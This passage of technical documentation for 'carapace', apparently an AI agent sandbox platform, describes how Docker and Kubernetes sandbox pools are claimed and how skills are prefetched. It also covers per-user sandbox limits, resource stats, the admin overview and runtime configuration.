- **Claim.** A session first tries its user's ready hot members, then plain members, never another user's hot member. On a hot claim it relabels the member as the session's (dropping `carapace.hot`), points `/workspace`'s `origin` at the session's own Git URL and token, runs `git pull --ff-only` unless the clone is already at the server's `HEAD`, installs the commit hook, and revokes the pre-session token. All of that after the relabel, and the assignment line in the pod's log, is one exec (`claim setup`), since every exec costs a round trip of 0.2 to 0.5 s on Kubernetes; the server reads its own repo's `HEAD` locally and passes it in, so an unchanged repo costs no fetch. A plain claim runs the same exec with a fresh clone in place of the pull. The claim picks its member from the one listing the session start takes for the user's limit and its orphan check, which also says whether the member's pod is ready; it lists again only when a pool pass or another claim held the claim lock in between, since those are what add, claim and remove members. Any failure on that path destroys the member and revokes the token too, and the session continues with the next plain member or a cold start, as without hot sandboxes. The `warm claim` span says whether the claim was hot (`hot`); `claim setup` says whether it pulled (`pulled`) or cloned (`cloned`).
- **Prefetch.** A ready hot member also substitutes the closures of the skills its user activated with `read_skill` in the last 30 days ([skill usage](skills.md#reading-a-skill-read_skill)), the most recently used first, from the builder cache. It only fills the store: `nix-store -r` installs nothing, so a skill's commands still reach `PATH` only through `read_skill`, whose profile sync then finds the paths local. One closure at a time: before each, `nix-store -r --dry-run` says what its missing paths take unpacked (their NarSize), and the prefetch stops before the first skill that would take what it added past `CARAPACE_SANDBOX_HOT_PREWARM_BUDGET_MIB` (default 1024): the store sits in the container layer, and passing the ephemeral-storage limit evicts the pod. A skill whose substitution fails, or whose paths the cache doesn't have, is skipped and doesn't count as done. Each `nix-store -r` runs under `timeout`, so it ends in the pod before the exec's own timeout gives up on it. Each `nix-store` gets the builder cache as `NIX_CONFIG` and the proxy with the pre-session token as `http_proxy` in its exec's environment, since the member has no session environment yet. It substitutes one path over one connection at a time (`max-substitution-jobs = 1`, `http-connections = 1`): the prefetch has no hurry, and live sessions share the server's proxy, the builder cache and the node's CPU with it. The proxy checks a pre-session token before any session token, since that check is in memory while a session token it does not hold yet is looked up in the database. The prefetch runs again on a later pool pass when the user's recent skills or their builds changed, or when the last run had a failed skill, adding to what is there and counting against the same budget. A claim cancels a prefetch in flight and kills its `nix-store` right away, before the claim setup; the paths it finished stay, and `read_skill` fetches the rest. Session sandboxes never prefetch: every exec there starts by killing leftover processes, without exceptions.
- **Restarts.** Pre-session tokens are not stored. The first pool pass after a server start destroys every member labelled `carapace.hot` it has no record of, and the refill brings the pool back. No token table, no re-attach.
- **Image changes.** A hot member with an outdated image is replaced like any pool member.
- **Running.** Pool members are never scaled down, hot ones included. Each costs its pod's reservations (`k8s_resource_requests_*`, by default 2 GiB of ephemeral storage).

### Per-user sandbox limit

A suspended sandbox keeps its storage until its session is deleted, archived or reset, so abandoned sessions pile up. Two settings bound that per user:

- `CARAPACE_SANDBOX_MAX_PER_USER` (default `100`, `0` disables): when a session without a sandbox needs one (cold create or warm-pool claim) and its owner already holds that many, the start fails with "You have 100/100 sandboxes. Delete old sessions to start a new one." The agent sees this as a failed tool call; the web API answers `409`. Resuming or recreating a session's existing sandbox never adds one and is never refused. The check runs under the per-session startup lock only, so parallel starts of different sessions can overshoot the limit slightly.
- `CARAPACE_SANDBOX_WARN_PER_USER` (default `20`, `0` disables): from this count on, the web UI sidebar shows a warning to delete old sessions. At the hard limit it shows an error instead. The numbers come from `GET /api/sandboxes/usage`.

What counts as a sandbox depends on the runtime:

- **Kubernetes**: every session StatefulSet, running or scaled to 0 (each holds a session PVC).
- **Docker**: every session with a container or a kept workspace directory (`sessions/{sid}/workspace/`). Suspending removes the container, so an idle Docker sandbox exists only as its workspace, and resuming it recreates the container without counting as a new sandbox.

Unclaimed warm-pool members belong to no user and never count.

### Resource stats

The Environment tab of the web UI's inspector graphs the CPU, RAM and disk usage of a session's sandbox over the last 10 minutes, hour or day (`GET /api/sessions/{id}/sandbox/stats?window=10m|1h|24h`). A range shows up only once the history reaches back further than the range before it shows (10 minutes for `1h`, an hour for `24h`), measured from the oldest retained sample (`history_start`). Every 10 s the server reads the cgroup v2 files of each running sandbox (`cpu.stat`, `memory.current`, `memory.stat`, `memory.max`, `cpu.max`) with one exec, the same under Docker and Kubernetes:

- **CPU** is the `usage_usec` delta between two reads over the wall time between them, as a share of the sandbox's cores: the `cpu.max` quota, or the CPUs visible in the container (`nproc`) without one. 100 % means the sandbox uses its whole allowance.
- **RAM** is the working set, as `docker stats` and `kubectl top` show it: `memory.current` minus the page cache the kernel can drop right away (`inactive_file` in `memory.stat`), against the `memory.max` limit, if any.
- **Disk** is the workspace usage, measured once a minute and when a sandbox is first sampled, and carried forward in between. Docker walks the workspace bind mount on the host (`df` would report the host's filesystem), which costs time per file, hence the slower rate; Kubernetes runs `df` on the session PVC, whose provisioned size is the limit. A failed measurement keeps the previous value and leaves CPU and RAM alone. While the sandbox runs, the storage line above the graphs shows this value too, instead of the one measured at the last scale-down.

The exec goes to the runtime directly, not through the agent's exec path: sampling doesn't reset the idle timeout, kill leftover processes or enter the action log. The values come from inside the sandbox, so a process there can fake them; they are displayed and named in the agent's [memory note](#memory-and-cpu-limits), and nothing acts on them.

The history is kept in memory and lost on a server restart: 10 s samples for an hour, and one-minute buckets for a day (CPU averaged, RAM and disk at their peak, so short spikes survive). It outlives a scale-down, so the graphs show the gap, and is dropped a day after the session's newest sample or when the session is deleted or archived.

### Admin overview

Admins see every sandbox of the instance under Admin → Sandboxes (`GET /api/admin/sandboxes`, admin scope, read-only). The page polls every 10 s. A click on a column header (all but Prefetch) sorts by it, another click reverses; rows without a value stay last, and the order survives the refresh. One row per sandbox:

- **Kind**: `warm` (an unclaimed warm-pool member), `hot` (a pool member pre-assigned to a user, see [Hot sandboxes](#hot-sandboxes)), `assigned` (a session's sandbox that has a container or pod) or `scaled down` (a session's sandbox that kept only its storage: a StatefulSet at 0 replicas on Kubernetes, a workspace directory without a container on Docker).
- **User and session**: the session's owner and title, joined from the session table, as plain text: session pages are their owner's only, admins included. A hot member shows the user it is pre-assigned to; other pool members have neither.
- **Name**: the runtime's name for the sandbox, the handle for `kubectl` or `docker`, under the session; a click copies it. On Kubernetes it is the StatefulSet, which a claimed pool member keeps (`carapace-sandbox-pool-…`), so it can't be derived from the session. On Docker it is the container, or `sessions/<id>/workspace` for a suspended sandbox.
- **State**: `running`, `starting` (a StatefulSet whose pod is not ready yet), `stopped` (a Docker container that is not running) or `scaled down`.
- **Age**: when the StatefulSet or container was created. A suspended Docker sandbox has none.
- **Image**, marked `stale` when it is not the configured `CARAPACE_SANDBOX_BASE_IMAGE` (see [Image changes](#container-lifecycle)).
- **Prefetch**: on a hot member, how many of its user's recently used skills have their closures in its store (`2/5 skills`), once its first prefetch has started.
- **CPU and memory**: the newest sample of the [resource stats](#resource-stats) above, only while the sandbox runs (the history outlives a stop or scale-down by a day), so only for a session's running sandbox this server has sampled. Pool members and sandboxes that are not running show none.
- **Disk**: the workspace usage, against the provisioned volume on Kubernetes. A running, sampled sandbox shows the newest sample's value; otherwise (not running, or not measured yet) it shows the value measured after its session's last turn or right before its scale-down (the same as the inspector's storage line), muted, with its age in the tooltip. Pool members show none.

The list comes from the runtime (StatefulSets or containers labelled with this instance), so it also shows sandboxes no session row knows anymore. The Docker runtime has no warm pool, so there it lists session sandboxes only.

## Runtimes

carapace supports two sandbox runtimes, configured via `CARAPACE_SANDBOX_RUNTIME`:

### Docker

The default runtime. Uses the Docker socket (`/var/run/docker.sock`) to manage containers. Sandbox containers run on an internal Docker network (`carapace-sandbox-<instance>`, see below) with no direct internet access. If the server's own container is on a network whose name ends in `_carapace-sandbox-<instance>` (Docker Compose prefixes networks with the project name), sandboxes go there.

### Kubernetes

For cluster deployments. Sandbox sessions run as Kubernetes StatefulSets with per-session PVCs (via `volumeClaimTemplates`). Commands are executed via the Kubernetes exec API. On idle timeout the StatefulSet is scaled to 0 replicas (PVC retained); on resume it's scaled back to 1. The warm-pool claim path is currently implemented here: generic prestarted base sandboxes can be claimed for new sessions when `CARAPACE_SANDBOX_WARM_POOL_SIZE` is set. See [kubernetes.md](kubernetes.md) for full details.

Both runtimes implement the same `ContainerRuntime` interface, so the rest of carapace doesn't need to know which backend is in use.

### Instances

Several carapace servers can share one Docker daemon or Kubernetes namespace, for example a deployment and development stacks. `CARAPACE_SANDBOX_INSTANCE` (default `default`) keeps them apart: every sandbox resource (containers or StatefulSets, including warm-pool members) carries the label `carapace.instance=<instance>`, and a server lists only its own. Startup orphan cleanup, reconciliation and the warm pool therefore never touch another instance's sandboxes. On Docker the instance also names the sandbox network, `carapace-sandbox-<instance>`. Container and StatefulSet names don't include it, so two instances can't run a sandbox of the same id. Session ids are random, so that only matters for a copied data dir. The value must be a valid Kubernetes label value: up to 63 letters, digits, `-`, `_` and `.`, starting and ending with a letter or digit.

### Server address

Sandboxes reach the server's proxy (`CARAPACE_SANDBOX_PROXY_PORT`, default `3128`) and sandbox API (`CARAPACE_SERVER_SANDBOX_PORT`, default `8322`) on one host:

- `CARAPACE_SANDBOX_SERVER_HOST`, a host name or IP, when set. A host name has to resolve inside the sandbox, which has no DNS beyond Docker's embedded resolver: in practice the name of a container on the sandbox network, such as a relay that forwards both ports to the server.
- Otherwise the server container's IP on the sandbox network (Docker), or the ClusterIP of `CARAPACE_SANDBOX_K8S_SERVER_SERVICE` (Kubernetes).

A server that runs outside a container has no such default and refuses to start without `CARAPACE_SANDBOX_SERVER_HOST`. There is no gateway fallback: Docker Desktop keeps the bridge gateway inside its VM, where nothing reaches a server on the Mac.

The listeners bind to loopback by default: `CARAPACE_SERVER_HOST` (main API) and `CARAPACE_SERVER_SANDBOX_HOST` (sandbox API and proxy) are both `127.0.0.1`. The server image sets both to `0.0.0.0`, so Compose and the Helm chart need nothing. A server outside a container either binds the sandbox listeners to an address the sandboxes' path arrives at, or keeps them on loopback behind a relay container on the sandbox network, as the [dev stack](development.md#how-sandboxes-reach-the-server) does.

## Docker socket

In Docker mode, carapace needs access to the Docker socket:

```yaml
services:
  carapace:
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
```

The server uses the Docker SDK for Python to manage container lifecycle, and `docker exec` for command execution.
